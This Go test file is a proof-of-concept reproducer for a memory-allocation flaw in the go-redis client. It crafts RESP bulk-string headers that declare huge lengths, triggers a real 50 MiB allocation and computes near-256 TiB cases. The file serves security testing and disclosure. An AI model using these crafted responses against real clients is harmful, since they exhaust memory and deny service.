package libsfuzz

// Deterministic reproducer for this pass's finding: a malicious/compromised
// target Redis server can make a real *redis.Client (the exact object
// internal/dynamic/redis.go and internal/rotation/redis.go construct)
// attempt a disproportionately large allocation in response to an ACL
// command, from a tiny number of actual bytes on the wire — distinct from
// PR #19's confirmed panic (that finding used a declared count so extreme
// Go's own runtime rejects it outright; this one uses a declared count the
// runtime does NOT reject, so the allocation is actually attempted).
//
// Two sub-tests:
//   - a REAL 50 MiB allocation, driven through the real client (safe to
//     actually perform once, deterministically, in a normal test process —
//     unlike the sustained fuzz loop in redis_alloc_fuzz_test.go, which caps
//     at the same order of magnitude specifically to stay safe across many
//     repeated iterations).
//   - a COMPUTED-ONLY (never allocated) extreme case, showing there is no
//     ceiling short of the Go runtime's own 256 TiB (1<<48) guard.
import (
	"fmt"
	"strconv"
	"testing"
)

func TestRedisAllocationDisproportion_PoC(t *testing.T) {
	t.Run("real 50MiB allocation from a 20-byte wire response", func(t *testing.T) {
		const declaredAllocBytes = 50 << 20        // 50 MiB target allocation
		wireBody := []byte("01234567890123456789") // 20 real body bytes ever sent
		n := int64(declaredAllocBytes) - 2         // readStringReply: make([]byte, n+2)

		resp := []byte{'$'}
		resp = append(resp, []byte(strconv.FormatInt(n, 10))...)
		resp = append(resp, '\r', '\n')
		resp = append(resp, wireBody...)

		delta := runOneDoRoundTripMeasured(t, resp, "50MiB PoC")

		headerLen := len(resp) - len(wireBody)
		totalWireBytes := headerLen + len(wireBody)
		ratio := float64(delta) / float64(totalWireBytes)

		t.Logf("CONFIRMED: %d real wire bytes (header %d bytes + body %d bytes) declaring a bulk string of length %d made the real go-redis client attempt a %d-byte allocation (measured via runtime.MemStats.TotalAlloc delta) — a %.0fx disproportion",
			totalWireBytes, headerLen, len(wireBody), n, delta, ratio)

		if delta < uint64(declaredAllocBytes)/2 {
			t.Fatalf("expected a real ~%d-byte allocation (TotalAlloc delta), only observed %d bytes — go-redis may have added a bound upstream (update this test/finding if so)", declaredAllocBytes, delta)
		}
	})

	t.Run("computed-only extreme case: no ceiling short of the runtime's own 256 TiB guard", func(t *testing.T) {
		// Deliberately NOT run through the real client — an allocation this
		// size (or the near-ceiling one below) is exactly the case this
		// whole investigation exists to avoid ever actually attempting.
		// computeGoRedisAllocBytes mirrors go-redis's own arithmetic exactly
		// (readStringReply: make([]byte, n+2)) without calling make().
		const declaredCount = int64(2) << 30 // 2 GiB bulk string
		allocBytes, ok := computeGoRedisAllocBytes('$', declaredCount)
		if !ok {
			t.Fatalf("computeGoRedisAllocBytes rejected a value it should model")
		}
		const wireBytesSent = 20 // representative — same tiny wire footprint as the 50MiB case above
		ratio := float64(allocBytes) / float64(wireBytesSent)
		pctOfCeiling := 100 * float64(allocBytes) / float64(goRuntimeMaxAlloc)

		t.Logf("COMPUTED (not allocated): a %d real wire byte response declaring a %d-byte bulk string would make go-redis attempt a real %d-byte allocation before reading a single body byte — %.0fx disproportion, %.6f%% of the runtime's own maxAlloc ceiling (%d bytes / 256 TiB)",
			wireBytesSent, declaredCount, allocBytes, ratio, pctOfCeiling, goRuntimeMaxAlloc)

		if allocBytes >= goRuntimeMaxAlloc {
			t.Fatalf("test bug: chosen declaredCount already meets/exceeds goRuntimeMaxAlloc, not representative of the 'attempted, not rejected' zone")
		}

		// The true edge: the largest bulk-string count go-redis would still
		// ATTEMPT (not reject) is one where n+2 is just under maxAlloc — a
		// single ~17-byte RESP header on the wire is enough to make the real
		// client attempt a 256 TiB allocation.
		nearCeilingCount := int64(goRuntimeMaxAlloc) - 3 // so n+2 == maxAlloc-1
		nearCeilingAlloc, ok := computeGoRedisAllocBytes('$', nearCeilingCount)
		if !ok || nearCeilingAlloc >= goRuntimeMaxAlloc {
			t.Fatalf("nearCeilingCount computation did not land just under goRuntimeMaxAlloc as expected (got %d, ok=%v)", nearCeilingAlloc, ok)
		}
		header := fmt.Sprintf("$%d\r\n", nearCeilingCount)
		nearCeilingTiB := float64(nearCeilingAlloc) / float64(uint64(1)<<40)
		headerRatio := float64(nearCeilingAlloc) / float64(len(header))

		t.Logf("COMPUTED (not allocated): a %d-byte RESP header alone (%q) declares a bulk string that would make go-redis attempt a %d-byte (%.4f TiB) real allocation — %.0fx the wire bytes needed to trigger it, only 3 bytes under the runtime's own 256 TiB rejection ceiling",
			len(header), header, nearCeilingAlloc, nearCeilingTiB, headerRatio)
	})
}
